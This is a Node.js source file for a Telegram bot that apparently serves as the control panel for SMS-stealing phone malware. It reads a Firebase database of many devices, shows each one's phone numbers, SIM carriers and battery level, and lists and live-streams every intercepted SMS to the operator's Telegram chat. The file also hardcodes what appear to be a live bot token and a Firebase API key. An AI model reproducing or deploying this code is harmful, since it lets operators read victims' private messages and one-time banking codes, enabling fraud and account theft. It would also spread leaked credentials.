/**
 * Device Monitor Bot - Real-time Firebase to Telegram
 * 
 * STEP TO ADD YOUR CREDENTIALS:
 * 1. Look for lines that say "REPLACE_WITH_YOUR_..."
 * 2. Paste your values there
 */

const { Telegraf, Markup } = require('telegraf');
const EventSource = require('eventsource');
const fs = require('fs');
const path = require('path');

// ============================================
// STEP 1: REPLACE THESE WITH YOUR VALUES
// ============================================

// REPLACE_WITH_YOUR_TELEGRAM_BOT_TOKEN
// How to get: Message @BotFather on Telegram, create new bot, copy the token
const BOT_TOKEN = '8640692219:AAFgSfpSUYlbh_fZXzFTA1I2xZqHG_s1q9U';

// REPLACE_WITH_YOUR_DATABASE_URL
// Example: https://your-project-default-rtdb.firebaseio.com/
const DATABASE_URL = 'https://rto9-d2b33-default-rtdb.firebaseio.com';

// REPLACE_WITH_YOUR_TELEGRAM_USER_ID
// How to get: Message @userinfobot on Telegram, it will show your ID
const AUTHORIZED_USER_ID = '8640692219';

// OPTIONAL: If your database needs auth token (rare)
// Leave empty '' if not needed
const AUTH_TOKEN = 'AIzaSyC5pP7ZRx9h_Puc3nvbQ7-O8zzxVPXnl54'; // REPLACE_WITH_AUTH_TOKEN_OR_LEAVE_EMPTY

// ============================================
// DON'T TOUCH ANYTHING BELOW THIS LINE
// ============================================

const DATA_FILE = path.join(__dirname, 'monitoring_data.json');

// State management
let monitoringSession = null;
let deviceList = [];
let currentDeviceId = null;
let eventSource = null;
let lastSmsTimestamp = 0;

// Helper: Load saved session
function loadSession() {
  try {
    if (fs.existsSync(DATA_FILE)) {
      const data = JSON.parse(fs.readFileSync(DATA_FILE, 'utf8'));
      currentDeviceId = data.deviceId || null;
      lastSmsTimestamp = data.lastSmsTimestamp || 0;
      console.log('Loaded saved session:', data);
      return true;
    }
  } catch (e) {
    console.log('No saved session found');
  }
  return false;
}

// Helper: Save session
function saveSession() {
  const data = {
    deviceId: currentDeviceId,
    lastSmsTimestamp: lastSmsTimestamp,
    savedAt: new Date().toISOString()
  };
  fs.writeFileSync(DATA_FILE, JSON.stringify(data, null, 2));
}

// Helper: Build Firebase URL
function buildUrl(path) {
  let url = `${DATABASE_URL}${path}.json`;
  if (AUTH_TOKEN) {
    url += `?auth=${AUTH_TOKEN}`;
  }
  return url;
}

// Helper: Build EventSource URL (for real-time)
function buildStreamUrl(path) {
  let url = `${DATABASE_URL}${path}.json`;
  const separator = AUTH_TOKEN ? '&' : '?';
  url += `${separator}sse=true`;
  return url;
}

// Initialize bot
const bot = new Telegraf(BOT_TOKEN);

// Authorization check


// ============================================
// COMMAND: /start
// ============================================
bot.command('start', async (ctx) => {
  await ctx.reply(
    '👋 *Welcome to Device Monitor Bot!*\n\n' +
    'This bot monitors your Firebase devices in real-time.\n\n' +
    '*Commands:*\n' +
    '/devices - List all devices\n' +
    '/monitor - Start monitoring saved device\n' +
    '/stop - Stop monitoring\n' +
    '/status - Show current status\n' +
    '/refresh - Force refresh data\n\n' +
    '_Loading your devices..._',
    { parse_mode: 'Markdown' }
  );
  
  // Auto-fetch devices
  await fetchAndShowDevices(ctx);
});

// ============================================
// FUNCTION: Fetch and Show Devices
// ============================================
async function fetchAndShowDevices(ctx) {
  try {
    await ctx.reply('📡 Fetching device list...');
    
    // Fetch user_list
    const userListUrl = buildUrl('user_list');
    const userListRes = await fetch(userListUrl);
    const userList = await userListRes.json();
    
    // Fetch user_data for online status
    const userDataUrl = buildUrl('user_data');
    const userDataRes = await fetch(userDataUrl);
    const userData = await userDataRes.json();
    
    if (!userList || Object.keys(userList).length === 0) {
      return ctx.reply('❌ No devices found in database.');
    }
    
    deviceList = [];
    const buttons = [];
    
    let index = 1;
    for (const [deviceId, listData] of Object.entries(userList)) {
      const data = userData?.[deviceId] || {};
      const isOnline = String(data.status).toLowerCase() === 'online' || data.status === true;
      const deviceName = listData.d_name || data.d_name || 'Unknown Device';
      const battery = data.battery || '?';
      
      deviceList.push({
        id: deviceId,
        name: deviceName,
        online: isOnline,
        battery: battery
      });
      
      const statusEmoji = isOnline ? '🟢' : '🔴';
      const buttonText = `${index}. ${statusEmoji} ${deviceName} (${deviceId.slice(0, 8)}...)`;
      
      buttons.push([Markup.button.callback(buttonText, `select_${deviceId}`)]);
      index++;
    }
    
    buttons.push([Markup.button.callback('🔄 Refresh List', 'refresh_devices')]);
    
    await ctx.reply(
      '📱 *Choose a device to monitor:*\n\n' +
      'Click on any device below:',
      {
        parse_mode: 'Markdown',
        ...Markup.inlineKeyboard(buttons)
      }
    );
    
  } catch (error) {
    console.error('Error fetching devices:', error);
    ctx.reply(`❌ Error: ${error.message}\n\nMake sure your DATABASE_URL is correct.`);
  }
}

// ============================================
// ACTION: Select Device
// ============================================
bot.action(/select_(.+)/, async (ctx) => {
  const deviceId = ctx.match[1];
  currentDeviceId = deviceId;
  saveSession();
  
  await ctx.answerCbQuery(`Selected: ${deviceId}`);
  await showDeviceDetails(ctx, deviceId);
});

// ============================================
// FUNCTION: Show Device Details
// ============================================
async function showDeviceDetails(ctx, deviceId, editMessage = false) {
  try {
    // Fetch all data for this device
    const [userData, userList, userSms] = await Promise.all([
      fetch(buildUrl(`user_data/${deviceId}`)).then(r => r.json()),
      fetch(buildUrl(`user_list/${deviceId}`)).then(r => r.json()),
      fetch(buildUrl(`user_sms/${deviceId}`)).then(r => r.json())
    ]);
    
    if (!userData) {
      return ctx.reply('❌ Device data not found.');
    }
    
    // Parse device info
    const deviceInfo = {};
    if (userData.Device_info) {
      userData.Device_info.split('\n').forEach(line => {
        const [key, ...val] = line.split(':');
        if (key && val.length) deviceInfo[key.trim()] = val.join(':').trim();
      });
    }
    
    const isOnline = String(userData.status).toLowerCase() === 'online' || userData.status === true;
    const smsCount = userSms ? Object.keys(userSms).length : 0;
    
    // Build message
    const message = [
      `📱 *Device: ${deviceId}*`,
      '',
      `*Status:* ${isOnline ? '🟢 ONLINE' : '🔴 OFFLINE'}`,
      `*Name:* ${userList?.d_name || userData.d_name || 'Unknown'}`,
      `*Model:* ${deviceInfo['Model'] || userData.d_name || 'Unknown'}`,
      `*OS:* ${deviceInfo['OS Version'] || 'Unknown'}`,
      `*Device Name:* ${deviceInfo['Device Name'] || 'Unknown'}`,
      `*Battery:* ${userData.battery || '?'}%`,
      `*Phone:* ${userData.phoneNumber || 'Not available'}`,
      `*Last Seen:* ${userData.TimeandDate || 'Unknown'}`,
      '',
      `*SIM 1:* ${userData.nameSim1 || 'N/A'} (${userData.typeSim1 || '?'})`,
      `*Number:* ${userData.numberSim1 || 'N/A'}`,
      '',
      `*SIM 2:* ${userData.nameSim2 || 'N/A'} (${userData.typeSim2 || '?'})`,
      `*Number:* ${userData.numberSim2 || 'N/A'}`,
      '',
      `*Total SMS:* ${smsCount}`,
      `*Serial:* ${userList?.user_serial || 'N/A'}`
    ].join('\n');
    
    const keyboard = Markup.inlineKeyboard([
      [
        Markup.button.callback('🔴 START SMS MONITORING', `start_monitor_${deviceId}`),
        Markup.button.callback('🔄 REFRESH', `refresh_device_${deviceId}`)
      ],
      [
        Markup.button.callback('📜 VIEW LAST 20 SMS', `view_sms_${deviceId}`),
        Markup.button.callback('🔙 CHANGE DEVICE', 'back_to_devices')
      ]
    ]);
    
    if (editMessage && ctx.callbackQuery) {
      await ctx.editMessageText(message, {
        parse_mode: 'Markdown',
        ...keyboard
      });
    } else {
      await ctx.reply(message, {
        parse_mode: 'Markdown',
        ...keyboard
      });
    }
    
  } catch (error) {
    console.error('Error showing device details:', error);
    ctx.reply(`❌ Error: ${error.message}`);
  }
}

// ============================================
// ACTION: View Last 20 SMS
// ============================================
bot.action(/view_sms_(.+)/, async (ctx) => {
  const deviceId = ctx.match[1];
  
  try {
    await ctx.answerCbQuery('Fetching SMS...');
    
    const smsRes = await fetch(buildUrl(`user_sms/${deviceId}`));
    const smsData = await smsRes.json();
    
    if (!smsData || Object.keys(smsData).length === 0) {
      return ctx.reply('📭 No SMS found for this device.');
    }
    
    // Sort by timestamp (newest first)
    const smsList = Object.entries(smsData)
      .map(([id, data]) => ({ id, ...data }))
      .sort((a, b) => (b.timestamp || 0) - (a.timestamp || 0))
      .slice(0, 20);
    
    // Update last seen timestamp
    if (smsList.length > 0) {
      lastSmsTimestamp = Math.max(...smsList.map(s => s.timestamp || 0));
      saveSession();
    }
    
    const messages = smsList.map((sms, idx) => {
      const time = sms.date || new Date(sms.timestamp).toLocaleString();
      const body = (sms.body || 'No content').slice(0, 200);
      return `${idx + 1}. 📩 *${sms.sender || 'Unknown'}*\n🕐 ${time}\n💬 ${body}\n`;
    });
    
    await ctx.reply(
      `📜 *Last 20 SMS for ${deviceId}:*\n\n` +
      messages.join('\n'),
      {
        parse_mode: 'Markdown',
        ...Markup.inlineKeyboard([
          [Markup.button.callback('🔴 START REAL-TIME MONITORING', `start_monitor_${deviceId}`)],
          [Markup.button.callback('🔙 Back to Device', `select_${deviceId}`)]
        ])
      }
    );
    
  } catch (error) {
    ctx.reply(`❌ Error fetching SMS: ${error.message}`);
  }
});

// ============================================
// ACTION: Start Monitoring
// ============================================
bot.action(/start_monitor_(.+)/, async (ctx) => {
  const deviceId = ctx.match[1];
  
  if (monitoringSession) {
    stopMonitoring();
  }
  
  currentDeviceId = deviceId;
  saveSession();
  
  await ctx.answerCbQuery('Starting real-time monitoring...');
  
  // Show last 20 SMS first
  await ctx.reply('📡 *Starting Real-Time SMS Monitoring*\n\nFirst, showing last 20 SMS:', {
    parse_mode: 'Markdown'
  });
  
  // Fetch and show existing SMS
  try {
    const smsRes = await fetch(buildUrl(`user_sms/${deviceId}`));
    const smsData = await smsRes.json();
    
    if (smsData) {
      const smsList = Object.entries(smsData)
        .map(([id, data]) => ({ id, ...data }))
        .sort((a, b) => (b.timestamp || 0) - (a.timestamp || 0))
        .slice(0, 20);
      
      if (smsList.length > 0) {
        lastSmsTimestamp = Math.max(...smsList.map(s => s.timestamp || 0));
        saveSession();
        
        // Show in batches of 5 to avoid flooding
        for (let i = 0; i < smsList.length; i += 5) {
          const batch = smsList.slice(i, i + 5);
          const text = batch.map(sms => formatSms(sms)).join('\n---\n');
          await ctx.reply(text, { parse_mode: 'Markdown' });
        }
      }
    }
  } catch (e) {
    console.log('Error fetching existing SMS:', e.message);
  }
  
  // Start real-time monitoring
  await ctx.reply(
    '✅ *Now monitoring in REAL-TIME*\n\n' +
    'New SMS will appear here instantly when they arrive.\n\n' +
    'Use /stop to stop monitoring or /refresh to force refresh.',
    { parse_mode: 'Markdown' }
  );
  
  startRealtimeMonitoring(ctx.chat.id, deviceId);
});

// ============================================
// FUNCTION: Format SMS
// ============================================
function formatSms(sms) {
  const time = sms.date || (sms.timestamp ? new Date(sms.timestamp).toLocaleString() : 'Unknown time');
  return [
    `📩 *From:* ${sms.sender || 'Unknown'}`,
    `🕐 *Time:* ${time}`,
    `📱 *SIM:* ${sms.sim_number || 'Unknown'}`,
    `💬 *Message:*\n${sms.body || 'No content'}`
  ].join('\n');
}

// ============================================
// FUNCTION: Start Real-Time Monitoring
// ============================================
function startRealtimeMonitoring(chatId, deviceId) {
  monitoringSession = {
    chatId,
    deviceId,
    startedAt: Date.now()
  };
  
  const streamUrl = buildStreamUrl(`user_sms/${deviceId}`);
  console.log('Starting EventSource:', streamUrl);
  
  eventSource = new EventSource(streamUrl);
  
  eventSource.onopen = () => {
    console.log('EventSource connected');
    bot.telegram.sendMessage(chatId, '🟢 *Real-time connection established*\nWaiting for new SMS...', {
      parse_mode: 'Markdown'
    });
  };
  
  eventSource.onmessage = (event) => {
    try {
      const data = JSON.parse(event.data);
      console.log('New data received:', data);
      
      if (!data || typeof data !== 'object') return;
      
      // Handle new SMS
      Object.entries(data).forEach(([smsId, smsData]) => {
        if (!smsData || typeof smsData !== 'object') return;
        
        const timestamp = smsData.timestamp || 0;
        
        // Only show if newer than last seen
        if (timestamp > lastSmsTimestamp) {
          lastSmsTimestamp = timestamp;
          saveSession();
          
          const message = [
            '🆕 *NEW SMS RECEIVED!*',
            '',
            formatSms(smsData)
          ].join('\n');
          
          bot.telegram.sendMessage(chatId, message, {
            parse_mode: 'Markdown'
          }).catch(err => console.error('Failed to send:', err));
        }
      });
      
    } catch (error) {
      console.error('Error processing message:', error);
    }
  };
  
  eventSource.onerror = (error) => {
    console.error('EventSource error:', error);
    bot.telegram.sendMessage(chatId, '⚠️ Connection error. Trying to reconnect...').catch(() => {});
    
    // Auto-reconnect after 3 seconds
    setTimeout(() => {
      if (monitoringSession?.deviceId === deviceId) {
        startRealtimeMonitoring(chatId, deviceId);
      }
    }, 3000);
  };
}

// ============================================
// FUNCTION: Stop Monitoring
// ============================================
function stopMonitoring() {
  if (eventSource) {
    eventSource.close();
    eventSource = null;
  }
  monitoringSession = null;
}

// ============================================
// COMMAND: /stop
// ============================================
bot.command('stop', (ctx) => {
  stopMonitoring();
  ctx.reply('⏹ *Monitoring stopped.*\n\nUse /devices to select another device.', {
    parse_mode: 'Markdown'
  });
});

// ============================================
// COMMAND: /refresh
// ============================================
bot.command('refresh', async (ctx) => {
  if (!currentDeviceId) {
    return ctx.reply('❌ No device selected. Use /devices first.');
  }
  
  // Restart monitoring with fresh connection
  stopMonitoring();
  await ctx.reply('🔄 Refreshing connection...');
  
  // Show device details again
  await showDeviceDetails(ctx, currentDeviceId);
  
  // Restart if was monitoring
  if (monitoringSession) {
    startRealtimeMonitoring(ctx.chat.id, currentDeviceId);
  }
});

// ============================================
// COMMAND: /monitor
// ============================================
bot.command('monitor', async (ctx) => {
  if (!currentDeviceId) {
    return ctx.reply('❌ No saved device. Use /devices to select one first.');
  }
  
  await ctx.reply(`📡 Resuming monitoring of ${currentDeviceId}...`);
  await showDeviceDetails(ctx, currentDeviceId);
  startRealtimeMonitoring(ctx.chat.id, currentDeviceId);
});

// ============================================
// COMMAND: /status
// ============================================
bot.command('status', (ctx) => {
  if (!currentDeviceId) {
    return ctx.reply('📭 No device being monitored.\nUse /devices to select one.');
  }
  
  const status = monitoringSession ? '🟢 ACTIVE' : '⏸ PAUSED';
  
  ctx.reply(
    `📊 *Current Status*\n\n` +
    `Device: ${currentDeviceId}\n` +
    `Monitoring: ${status}\n` +
    `Last SMS timestamp: ${lastSmsTimestamp || 'None'}\n\n` +
    `Use /monitor to resume or /stop to stop.`,
    { parse_mode: 'Markdown' }
  );
});

// ============================================
// ACTION: Refresh Device
// ============================================
bot.action(/refresh_device_(.+)/, async (ctx) => {
  const deviceId = ctx.match[1];
  await ctx.answerCbQuery('Refreshing...');
  await showDeviceDetails(ctx, deviceId, true);
});

// ============================================
// ACTION: Refresh Devices List
// ============================================
bot.action('refresh_devices', async (ctx) => {
  await ctx.answerCbQuery('Refreshing list...');
  await fetchAndShowDevices(ctx);
});

// ============================================
// ACTION: Back to Devices
// ============================================
bot.action('back_to_devices', async (ctx) => {
  await ctx.answerCbQuery('Going back...');
  await fetchAndShowDevices(ctx);
});

// ============================================
// ERROR HANDLING
// ============================================
bot.catch((err, ctx) => {
  console.error('Bot error:', err);
  ctx.reply('❌ An error occurred. Please try again.').catch(() => {});
});

// Start bot
console.log('Starting bot...');
bot.launch();

// Graceful shutdown
process.once('SIGINT', () => {
  stopMonitoring();
  bot.stop('SIGINT');
});
process.once('SIGTERM', () => {
  stopMonitoring();
  bot.stop('SIGTERM');
});

console.log('Bot is running!');